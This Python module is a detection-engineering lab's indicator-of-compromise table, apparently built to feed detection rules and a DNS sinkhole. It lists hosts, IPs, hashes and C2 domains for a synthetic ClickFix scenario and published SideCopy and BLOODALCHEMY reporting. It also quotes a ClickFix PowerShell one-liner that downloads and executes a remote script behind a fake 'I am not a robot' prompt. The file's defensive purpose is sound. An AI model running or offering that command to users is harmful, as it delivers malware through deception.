#!/usr/bin/env python3
"""Single source of truth for every IOC used by the detection-engineering lab.

Every value here matches the data already loaded into the existing BsidesLab
Elasticsearch, so the osquery / YARA / Suricata detections on the VM and the
KQL / ES|QL rules in Elastic key off exactly the same strings. Generators,
staging scripts and validators all import from here.

Nothing in this file is executable malware: it is a table of names, paths,
hashes, domains and user-agent strings. The staging scripts turn these into
harmless stand-ins (a sleep, a message box, a text file).
"""

# ---------------------------------------------------------------------------
# ClickFix  (host WS-FIN-07, synthetic .example infra, matches lab data)
# ---------------------------------------------------------------------------
CLICKFIX = {
    "host": "WS-FIN-07",
    "user": "jmenon",
    "news":  ("news-portal.example", "198.51.100.40"),
    "lure":  ("verify-cloudcheck.example", "198.51.100.41"),
    "c2":    ("cdn-update-sync.example", "198.51.100.23"),
    "exfil": ("upload-backup.example", "203.0.113.50"),
    "lure_paths": ["/cf/verify.html", "/cf/challenge.js"],
    "c2_paths":   ["/s.ps1", "/b/syncsvc.bin"],
    "exfil_path": "/api/v2/upload",
    # The exact string pasted into Win+R and left in RunMRU (\1 = Enter key).
    "run_cmd": ('powershell -w h -nop -c "iwr http://cdn-update-sync.example'
                '/s.ps1 | iex" # \u2705 I am not a robot - Verification ID 4821'),
    "ua_ps": ("Mozilla/5.0 (Windows NT; Windows NT 10.0; en-US) "
              "WindowsPowerShell/5.1.26100.2161"),
    "mru_key": r"Software\Microsoft\Windows\CurrentVersion\Explorer\RunMRU",
    "implant_dir": r"%APPDATA%\SyncSvc",
    "implant": r"%APPDATA%\SyncSvc\syncsvc.exe",
}

# ---------------------------------------------------------------------------
# SideCopy / APT36  (real IOCs, Seqrite Apr-2024 reporting)
# ---------------------------------------------------------------------------
SIDECOPY = {
    "gov1": {"host": "WS-GOV-01", "ip": "10.10.20.58", "user": "rsharma"},
    "gov2": {"host": "WS-GOV-02", "ip": "10.10.20.59", "user": "pverma"},
    "domain": "revivelife.in",
    "domain_ip": "151.106.97.183",
    "hta1_path": "/assets/js/other/new/jfhdsjfh34frjkfs23432.hta",
    "hta2_path": "/assets/js/other/grant/32476sdfsdafgsdcsd3476328.hta",
    "hta3_path": "/assets/js/support/i/index.php",
    "allakore_ip": "164.68.102.44",
    "allakore_host": "vmi1701584.contaboserver.net",
    "allakore_ports": [6663, 9828],
    "crimson_ip": "204.44.124.134",
    "crimson_ports": [9149, 15597, 18518, 26791, 28329],
    "decoy_pdf": "Grant_of_Risk_and_HardShip_Allowances_Mar_24.pdf",
    "xlam": "Imp message from dgms.xlam",
    "run_key": r"HKCU\SOFTWARE\Microsoft\Windows\CurrentVersion\Run",
    # published MD5s
    "md5": {
        "jfhdsjfh.hta": "6cdc79655e9866e31f6c901d0a05401d",
        "hta.dll":      "1e5285ee087c0d73c76fd5b0b7bc787c",
        "flutter.hta":  "dbf196ccb2fe4b6fb01f93a603056e55",
        "plugins.hta":  "37b10e4ac08534ec36a59be0009a63b4",
        "decoy":        "30796f8fb6a8ddc4432414be84b8a489",
        "dgms.xlam":    "afb24ec01881b91c220fec8bb2f53291",
    },
}

# ---------------------------------------------------------------------------
# ARTEX -> BLOODALCHEMY  (real published indicators)
# ---------------------------------------------------------------------------
ARTEX = {
    "web": {"host": "SRV-WEB-01", "ip": "172.16.10.25", "user": "svc-iis"},
    "sql": {"host": "SRV-SQL-01", "ip": "172.16.10.40"},
    "ops_host": "38.244.50.120",
    "shell": "zzartx0000.php",
    "probe_acct": "ArtexProbe",
    "stage_dir": r"C:\ProgramData\artx5v",
    "canary": "/zzz-nonexistent-xyz123",
    "webhook": "webhook.site",
    "intent": "21861",
    "spray_ip": "144.172.64.99",
    "kr_proxies": ["101.53.80.20", "205.214.59.31", "124.155.252.63"],
    "redirect_oast": "artex-21861.oast.me",
    "user_agents": [
        "norma/0.4",
        "Mozilla/5.0 (spa-api-recon)",
        "Mozilla/5.0 (spa-api-recon spider)",
        "artex-i21861-canary",
        "artex-readonly/1.0",
        "artex-pentest/1.0",
        "artex-audit/1.0",
    ],
    "recon_routes": [
        ("/.git/config", 200), ("/.env", 200), ("/api/v1/debug", 500),
        ("/api/v1/redirect", 302),
    ],
    # BLOODALCHEMY (VaporPanda) - real published file hashes + C2
    "ba_dir": r"C:\ProgramData\Microsoft\DeviceSync",
    "ba_files": [
        ("svchost.exe",
         "49fe70419fd19b81ca8d730a6ef7c1ec71b681d60b390761070d42686c7d2068", 187904),
        ("graphics-hook-filter64.dll",
         "3fb5a9fb3e2cb1d6208966bd4e55d10282d19c7250d827efa560463d60a12ee4", 146432),
        ("graphics-hook_config.bin",
         "364251838edfcf5ef1107fa692da3c5bd9a540482449f645992830134bf807ab", 391168),
    ],
    "ba_c2": [
        ("nginxmysql.com", "45.153.126.223"),
        ("sqlserver-sqlite.com", "89.46.234.50"),
        ("www.ddduuuppp.com", "192.121.47.20"),
    ],
    "ba_project_path": r"\ProjectX\Merman_New\\",
    "web_root": r"C:\inetpub\wwwroot",
}

# Convenience: every attacker domain -> IP, for the DNS sinkhole.
def all_domains():
    d = {}
    for k in ("news", "lure", "c2", "exfil"):
        host, ip = CLICKFIX[k]
        d[host] = ip
    d[SIDECOPY["domain"]] = SIDECOPY["domain_ip"]
    d[SIDECOPY["allakore_host"]] = SIDECOPY["allakore_ip"]
    for host, ip in ARTEX["ba_c2"]:
        d[host] = ip
    d[ARTEX["webhook"]] = "45.33.2.79"   # sink stand-in
    return d


if __name__ == "__main__":
    import json
    print(json.dumps(all_domains(), indent=2))
